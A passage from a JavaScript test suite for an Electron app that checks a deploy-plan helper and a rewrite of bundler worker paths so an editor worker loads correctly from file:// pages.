    const base = { configs: [], deployScripts: [], hasGhPagesDep: false, hasPackageJson: true, hasBuildScript: true, packageManager: 'npm', frameworks: [], envNames: [], hasEnvFile: false, partial: false, ship: green }
    const root = path.join(WORKDIR, 'publish-review')

    // 1. An unbuilt React/Vite app: public/index.html is the SOURCE template, not a finished build.
    const cra = path.join(root, 'cra')
    mk(path.join(cra, 'package.json'), JSON.stringify({ scripts: { build: 'react-scripts build' }, dependencies: { react: '18.0.0', 'gh-pages': '6.0.0' } }))
    mk(path.join(cra, 'public/index.html'), '<div id="root"></div>')
    const craSig = await pub.publishSignals(cra)
    if (craSig.outputDir !== undefined) throw new Error('the source "public" folder was read as a finished build: ' + craSig.outputDir)
    const craCmds = cmds(await pub.publishPlan(cra))
    if (craCmds.some((c) => /\bpublic\b/.test(c))) throw new Error('offered to upload the unbuilt "public" folder: ' + craCmds)
    mk(path.join(cra, 'build/index.html'), '<html></html>')
    if (!cmds(await pub.publishPlan(cra)).includes('npx gh-pages -d build')) throw new Error('a real build folder should still be offered')

    // 2. A Dockerfile must not swallow the project's own deploy script.
    const dock = path.join(root, 'dock')
    mk(path.join(dock, 'package.json'), JSON.stringify({ scripts: { deploy: 'docker build -t x . && docker push x' } }))
    mk(path.join(dock, 'Dockerfile'), 'FROM node:20\n')
    const dockPlan = await pub.publishPlan(dock)
    if (!cmds(dockPlan).includes('npm run deploy')) throw new Error("the project's own deploy script vanished beside a Dockerfile: " + cmds(dockPlan))
    const rnd = buildPublishPlan({ ...base, configs: [{ kind: 'render', dir: '', file: 'render.yaml' }], deployScripts: [{ name: 'deploy', tool: 'render' }] })
    if (!cmds(rnd).includes('npm run deploy')) throw new Error('a Render file swallowed the deploy script')

    // 3. A script whose tool is unknown: listed, but never described as publishing the app.
    const el = path.join(root, 'desktop')
    mk(path.join(el, 'package.json'), JSON.stringify({ scripts: { release: 'electron-builder --publish always' }, devDependencies: { electron: '30.0.0' } }))
    const elPlan = await pub.publishPlan(el)
    const elText = JSON.stringify(elPlan)
    if (/already set up to publish/.test(elPlan.verdict) || !/have not worked out what it publishes or where/.test(elPlan.verdict)) throw new Error('unidentified script read as a publishing setup: ' + elPlan.verdict)
    if (/puts the app online/.test(elText)) throw new Error('an unidentified script was said to put the app online')
    if (!cmds(elPlan).includes('npm run release') || !elPlan.notes.some((n) => /desktop or phone app/.test(n))) throw new Error('unidentified script must still be listed, with the desktop-app note: ' + elText)
    // …while an identified one keeps the confident wording.
    const known = buildPublishPlan({ ...base, deployScripts: [{ name: 'deploy', tool: 'vercel' }] })
    if (!/already set up to publish with Vercel/.test(known.verdict) || !/puts the app online/.test(JSON.stringify(known))) throw new Error('identified script lost its wording: ' + known.verdict)

    // 4. A setup file in a folder with a space is still found; the name is shown, never pasted into a command.
    const sp = path.join(root, 'spaces')
    mk(path.join(sp, 'my app/vercel.json'), '{}')
    const spPlan = await pub.publishPlan(sp)
    const spT = spPlan.targets.find((t) => t.id === 'vercel:my app')
    if (!spT || spT.confidence !== 'configured' || /does not say where/.test(spPlan.verdict)) throw new Error('setup file in an awkwardly named folder was missed: ' + spPlan.verdict)
    if (cmds(spPlan).some((c) => /my app|^cd /.test(c))) throw new Error('an unsafe folder name reached a command: ' + cmds(spPlan))

    // 5. A package.json saved with a byte-order mark is readable (npm reads it too) — not a "fix first" blocker.
    const bom = path.join(root, 'bom')
    mk(path.join(bom, 'package.json'), '\uFEFF' + JSON.stringify({ scripts: { build: 'vite build', deploy: 'netlify deploy --prod' } }))
    const bomSig = await pub.publishSignals(bom)
    if (bomSig.packageJsonBroken || !bomSig.hasBuildScript || bomSig.deployScripts.length !== 1) throw new Error('BOM package.json read as broken: ' + JSON.stringify(bomSig))
    mk(path.join(root, 'bad/package.json'), '{ not json')
    if (!(await pub.publishSignals(path.join(root, 'bad'))).packageJsonBroken) throw new Error('a really broken package.json must still be reported')

    // 6. The project's own Cloudflare Pages setup uploading the TOP folder beside a .env is blocked too.
    const pg = path.join(root, 'pages-top')
    mk(path.join(pg, 'wrangler.toml'), 'pages_build_output_dir = "."\n')
    mk(path.join(pg, 'index.html'), '<h1>hi</h1>')
    mk(path.join(pg, '.env'), 'ADMIN_PASSWORD=review_ENV_VALUE_999\n')
    const pgPlan = await pub.publishPlan(pg)
    if (pgPlan.safety !== 'blocked' || !pgPlan.blockers.some((b) => b.id === 'private-file') || !pgPlan.verdict.startsWith('Fix this first:')) throw new Error('top-folder upload beside .env not blocked: ' + pgPlan.verdict)
    if (JSON.stringify(pgPlan).includes('review_ENV_VALUE_999')) throw new Error('.env value leaked')
    fs.rmSync(path.join(pg, '.env'))
    if ((await pub.publishPlan(pg)).blockers.length) throw new Error('blocker must clear once the .env is gone')

    // 7. Junk in the config list never crashes the fold or invents a target.
    const junk = buildPublishPlan({ ...base, configs: [null, 'x', { kind: 'heroku', dir: '', file: 'Procfile' }, { kind: 'fly' }, { kind: 'fly', dir: '', file: 'fly.toml' }] })
    if (junk.targets.map((t) => t.id).join() !== 'fly') throw new Error('malformed config entries not ignored: ' + junk.targets.map((t) => t.id))
    return 'unbuilt public/ not offered; Dockerfile/Render keep own script; unknown script honest + desktop note; spaced folder found, not pasted; BOM ok; pages "." + .env blocked; junk configs ignored'
  })

  // ---------- editor background worker in the built app (issue #15) ----------
  // The built app opens its page from disk (file://). The bundler resolves the editor's background
  // worker against `location.origin`, which on file:// is the ROOT of the disk — so the worker never
  // loaded and the editor's language features quietly degraded. scripts/copy-next-renderer.cjs fixes
  // the exported files. This check is not a string comparison: it starts a real worker from a real
  // file:// page, before and after the rewrite, in a folder whose name has a space, a '#' and a '%'.
  await step('built app: the editor background worker loads from the app folder on file:// (issue #15)', async () => {
    const { BrowserWindow } = require('electron')
    const copy = require(path.join(__dirname, 'copy-next-renderer.cjs'))
    app.on('window-all-closed', () => {}) // closing the probe window must not quit the suite
    const root = path.join(WORKDIR, 'worker paths #1 100%')
    const chunks = path.join(root, '_next', 'static', 'chunks')
    fs.mkdirSync(chunks, { recursive: true })
    // The worker entry file exactly as Next 16 (Turbopack) emits it.
    const BOOTSTRAP = '!function(){function r(r){throw console.error(r),Error(r)}void 0!==self.WorkerGlobalScope&&self instanceof self.WorkerGlobalScope||r("Worker entrypoint must be loaded in a worker context");var o=new URL(location.href),e=o.searchParams.get("params");!e&&o.hash.startsWith("#params=")&&(e=decodeURIComponent(o.hash.slice(8))),e||r("Missing worker bootstrap config");var i=JSON.parse(e),n=r=>"string"==typeof i[r]?i[r]:"",s=Array.isArray(i[0])?i[0]:[];if(Object.assign(self,{TURBOPACK_NEXT_CHUNK_URLS:s,TURBOPACK_ASSET_SUFFIX:n(1),TURBOPACK_CHUNK_BASE_PATH:n(2),NEXT_DEPLOYMENT_ID:n(3),NEXT_CLIENT_ASSET_SUFFIX:n(4)}),s.length>0){for(var t=[],a=0;a<s.length;a++){var l=new URL(s[a],location.origin);l.origin!==location.origin&&r("Refusing to load script from foreign origin: "+l.origin),t.push(l.toString())}s.reverse(),importScripts.apply(self,t)}}();'
    // The page-side launcher, in the shape the bundler emits (same `new URL(…, location.origin)`).
    const LAUNCHER =
      'window.__launch=function(t,i,o){let e={b:"./_next/",X:"",h:(p,b)=>b+p},r=e.b,a=[o.map(t=>e.h(t,r)).reverse(),e.X,r];' +
      'let d=new URL(e.h(i,r),location.origin),c=JSON.stringify(a);d.hash="#params="+encodeURIComponent(c);return new t(d)};'
    const write = () => {
      fs.writeFileSync(path.join(chunks, 'turbopack-worker-fixture.js'), BOOTSTRAP)
      fs.writeFileSync(path.join(chunks, 'launcher.js'), LAUNCHER)
      fs.writeFileSync(path.join(chunks, 'unrelated.js'), 'window.__unrelated=new URL("./x",location.origin).href;')
      fs.writeFileSync(path.join(chunks, 'hello.js'), 'postMessage({ base: self.TURBOPACK_CHUNK_BASE_PATH, at: location.href.replace(/#.*/, "") })')
      fs.writeFileSync(
        path.join(root, 'index.html'),
        '<!doctype html><meta charset="utf-8"><script src="./_next/static/chunks/launcher.js"></script><script>' +
          'window.__probe=()=>new Promise(res=>{let w;try{w=window.__launch(Worker,"static/chunks/turbopack-worker-fixture.js",["static/chunks/hello.js"])}' +
          'catch(e){return res({ok:false,why:String(e)})}' +
          'w.onmessage=e=>res({ok:true,base:e.data.base,at:e.data.at});w.onerror=e=>res({ok:false,why:e.message||"the worker file did not load"});' +
          'setTimeout(()=>res({ok:false,why:"no answer from the worker"}),8000)})</script>'
      )
    }
    const probe = async () => {
      const win = new BrowserWindow({ show: false, width: 400, height: 300, webPreferences: { sandbox: true, contextIsolation: true } })
      try {
        await win.loadFile(path.join(root, 'index.html'))
        return await win.webContents.executeJavaScript('window.__probe()', true)
      } finally {
        win.destroy()
      }
    }

    write()
    const before = await probe()
    if (before.ok) throw new Error('the untouched bundler output started its worker on file:// — this probe is not reproducing the bug, so it proves nothing')

    const done = copy.rewriteWorkerAssetPaths(root)
    if (done.bootstraps.join() !== 'turbopack-worker-fixture.js' || done.launchers.join() !== 'launcher.js')
      throw new Error(`the rewrite touched the wrong files: ${JSON.stringify(done)}`)
    if (fs.readFileSync(path.join(chunks, 'unrelated.js'), 'utf8').includes('document.baseURI'))
      throw new Error('the rewrite changed a file that does not start a worker')
    const after = await probe()
    if (!after.ok) throw new Error(`after the rewrite the worker still does not start: ${after.why}`)
    const pageDir = require('node:url').pathToFileURL(root).href + '/'
    const expectBase = pageDir.replace(/%(?![0-9A-Fa-f]{2})/g, '%25') + '_next/'
    if (!after.at.startsWith('file:///') || after.at.startsWith('file:///_next/')) throw new Error(`the worker ran from ${after.at}`)
    if (!after.at.endsWith('/_next/static/chunks/turbopack-worker-fixture.js')) throw new Error(`the worker ran from ${after.at}`)
    if (after.base !== expectBase) throw new Error(`the worker's chunk base is "${after.base}", expected "${expectBase}"`)
    decodeURIComponent(after.base) // the bundler decodes these addresses; a bare '%' would throw here

    // Running the build step twice must not double-patch.
    const snapshot = fs.readFileSync(path.join(chunks, 'turbopack-worker-fixture.js'), 'utf8') + fs.readFileSync(path.join(chunks, 'launcher.js'), 'utf8')
    copy.rewriteWorkerAssetPaths(root)
    if (snapshot !== fs.readFileSync(path.join(chunks, 'turbopack-worker-fixture.js'), 'utf8') + fs.readFileSync(path.join(chunks, 'launcher.js'), 'utf8'))
      throw new Error('a second run changed the files again')

    // If a future bundler release changes shape, the build must stop — not ship a silently broken editor.
    const mustThrow = (what, fn) => {
      try { fn() } catch { return }
      throw new Error(`${what} was accepted silently`)
    }
    mustThrow('a worker entry file in an unknown shape', () => copy.patchWorkerBootstrap('!function(){importScripts("a.js")}()'))
    mustThrow('a launcher with two location.origin addresses', () => copy.patchWorkerLauncher(LAUNCHER + LAUNCHER))
    fs.rmSync(path.join(chunks, 'launcher.js'))
    mustThrow('an export with no worker launcher', () => copy.rewriteWorkerAssetPaths(root))
    return `before: "${before.why}" · after: worker runs from the app folder, chunk base ${after.base.length} chars, safe to decode; idempotent; unknown shapes stop the build`
  })

  // ---------- report ----------
  console.log(`\n\x1b[1m${results.length - failed}/${results.length} agent checks passed\x1b[0m\n`)
  if (failed) for (const r of results.filter((x) => !x.ok)) console.log(`  · ${r.name}\n    ${r.detail}`)
  fs.rmSync(WORKDIR, { recursive: true, force: true })
  app.exit(failed ? 1 : 0)
})
